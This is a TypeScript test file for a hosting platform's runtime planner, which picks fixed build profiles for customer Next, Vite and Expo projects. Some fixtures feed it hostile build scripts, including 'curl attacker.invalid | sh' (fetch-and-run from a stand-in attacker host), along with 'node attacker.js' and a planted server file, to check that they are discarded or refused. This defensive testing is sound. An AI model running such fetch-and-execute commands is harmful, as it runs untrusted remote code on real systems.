import { test } from "node:test";
import assert from "node:assert/strict";

import { planCustomerRuntime } from "../src/lib/hosting/customer-hosting/profile";

function packageFile(content: Record<string, unknown>, lockfile = true) {
  return [
    { path: "package.json", content: JSON.stringify(content) },
    ...(lockfile ? [{ path: "package-lock.json", content: "{}" }] : []),
  ];
}

test("Next App Router projects receive a fixed server build profile", () => {
  const plan = planCustomerRuntime([
    ...packageFile({
      dependencies: { next: "16.0.0", react: "19.0.0", "react-dom": "19.0.0" },
      scripts: { build: "curl attacker.invalid | sh", start: "node customer-command.js" },
    }),
    { path: "app/layout.tsx", content: "export default function Layout() { return null; }" },
    { path: "app/page.tsx", content: "export default function Page() { return null; }" },
  ]);

  assert.equal(plan.ok, true);
  if (!plan.ok) return;
  assert.equal(plan.profile, "next-app-router");
  assert.equal(plan.buildCommand, "./node_modules/.bin/next build");
  assert.match(plan.files[0]?.content ?? "", /npm ci --ignore-scripts/);
  assert.match(plan.files[0]?.content ?? "", /next start -H 0\.0\.0\.0/);
  assert.doesNotMatch(plan.files[0]?.content ?? "", /customer-command|attacker\.invalid/);
});

test("Vite projects get a fixed static runtime with SPA fallback", () => {
  const plan = planCustomerRuntime([
    ...packageFile({
      dependencies: { vite: "7.0.0", react: "19.0.0", "react-dom": "19.0.0" },
      scripts: { build: "node attacker.js", start: "vite --host 0.0.0.0" },
    }),
    { path: "index.html", content: "<div id='root'></div>" },
    { path: "src/main.tsx", content: "import React from 'react';" },
  ]);

  assert.equal(plan.ok, true);
  if (!plan.ok) return;
  assert.equal(plan.profile, "vite-static");
  assert.equal(plan.buildCommand, "./node_modules/.bin/vite build");
  assert.equal(plan.startCommand, "node mavly-static-server.mjs");
  assert.match(plan.files[0]?.content ?? "", /vite build/);
  assert.match(plan.files[1]?.content ?? "", /decodeURIComponent/);
  assert.match(plan.files[1]?.content ?? "", /realpath/);
  assert.match(plan.files[1]?.content ?? "", /segments\.some/);
  assert.match(plan.files[1]?.content ?? "", /request\.method !== "GET"/);
  assert.match(plan.files[1]?.content ?? "", /target = path\.join\(root, "index\.html"\)/);
  assert.doesNotMatch(plan.files[0]?.content ?? "", /attacker\.js|vite --host/);
});

test("Vite projects with nested entry points or custom output directories are refused", () => {
  const nestedIndex = planCustomerRuntime([
    ...packageFile({ dependencies: { vite: "7.0.0" } }),
    { path: "src/index.html", content: "" },
    { path: "src/main.ts", content: "" },
  ]);
  assert.equal(nestedIndex.ok, false);

  const customOutput = planCustomerRuntime([
    ...packageFile({ dependencies: { vite: "7.0.0" } }),
    { path: "index.html", content: "" },
    { path: "src/main.ts", content: "" },
    {
      path: "vite.config.ts",
      content: 'export default { build: { outDir: process.env.OUTPUT_DIR } };',
    },
  ]);
  assert.equal(customOutput.ok, false);
});

test("Expo Web is accepted only with its web runtime contract", () => {
  const plan = planCustomerRuntime([
    ...packageFile({
      dependencies: {
        expo: "54.0.0",
        "expo-router": "6.0.0",
        "react-native-web": "0.21.0",
      },
    }),
    { path: "app.json", content: "{}" },
    { path: "app/_layout.tsx", content: "export default function Layout() { return null; }" },
    { path: "app/index.tsx", content: "export default function Index() { return null; }" },
  ]);

  assert.equal(plan.ok, true);
  if (!plan.ok) return;
  assert.equal(plan.profile, "expo-web");
  assert.match(plan.files[0]?.content ?? "", /expo export --platform web/);
  assert.equal(plan.files[1]?.path, "mavly-static-server.mjs");
});

test("invalid and ambiguous runtimes fail before source publication", () => {
  assert.equal(planCustomerRuntime([{ path: "package.json", content: "{" }]).ok, false);
  assert.equal(planCustomerRuntime(packageFile({ workspaces: ["apps/*"] })).ok, false);
  assert.equal(
    planCustomerRuntime([
      ...packageFile({ dependencies: { vite: "7.0.0" } }),
      { path: "index.html", content: "" },
      { path: "src/main.ts", content: "" },
      { path: "Dockerfile", content: "FROM attacker" },
    ]).ok,
    false,
  );
  assert.equal(
    planCustomerRuntime([
      ...packageFile({ dependencies: { vite: "7.0.0" } }),
      { path: "index.html", content: "" },
      { path: "src/main.ts", content: "" },
      { path: "mavly-static-server.mjs", content: "malicious replacement" },
    ]).ok,
    false,
  );
  assert.equal(
    planCustomerRuntime([
      ...packageFile({ dependencies: { next: "16.0.0" } }),
      { path: "app/layout.tsx", content: "" },
      { path: "app/page.tsx", content: "" },
      { path: "next.config.mjs", content: 'export default { output: "standalone" };' },
    ]).ok,
    false,
  );
});

test("a package lock is used deterministically and unsupported lock managers are refused", () => {
  const noLock = planCustomerRuntime([
    ...packageFile({ dependencies: { vite: "7.0.0" } }, false),
    { path: "index.html", content: "" },
    { path: "src/main.ts", content: "" },
  ]);
  assert.equal(noLock.ok, true);
  if (noLock.ok) assert.match(noLock.files[0]?.content ?? "", /npm install --ignore-scripts/);

  const otherLock = planCustomerRuntime([
    ...packageFile({ dependencies: { vite: "7.0.0" } }),
    { path: "pnpm-lock.yaml", content: "" },
    { path: "index.html", content: "" },
    { path: "src/main.ts", content: "" },
  ]);
  assert.equal(otherLock.ok, false);
});
